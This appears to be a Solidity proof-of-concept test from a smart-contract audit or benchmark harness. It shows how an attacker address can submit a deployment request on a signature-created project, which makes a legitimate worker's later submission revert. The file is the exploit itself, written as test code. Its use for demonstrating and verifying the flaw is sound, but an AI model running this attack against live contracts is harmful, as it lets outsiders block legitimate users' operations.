// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_213_L05_r1 {
    mapping(uint256 => address) public ownerOf;
    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_213_L05_r1 is ExhibitHarness {
    SimpleNFT_213_L05_r1 nft;
    address signer;
    address worker = address(0xB0B);
    address attacker = address(0xBAD);
    address relayer = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        signer = vm.addr(0xA11CE);
        nft = new SimpleNFT_213_L05_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        bytes32 proj1 = bytes32(uint256(1));
        bytes32 req1 = _createSimpleRequest(proj1);
        bytes memory data1 = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), proj1, req1
        );
        vm.prank(worker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        bytes32 proj2 = bytes32(uint256(2));
        bytes32 req2 = _createSigRequest(proj2);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(proj2, req2);

        bytes memory data2 = abi.encodeWithSelector(
            bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), proj2, req2
        );
        vm.prank(worker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "after probe should revert");
    }

    function _createSimpleRequest(bytes32 proj) private returns (bytes32) {
        vm.prank(address(0x1111));
        return blueprint.createProjectIDAndDeploymentRequest(proj, "proposal1", "url1");
    }

    function _createSigRequest(bytes32 proj) private returns (bytes32) {
        string memory prop = "proposal2";
        string memory url = "url2";
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(relayer);
        return blueprint.createAgentWithSigWithNFT(proj, prop, address(0), url, sig, 1);
    }
}
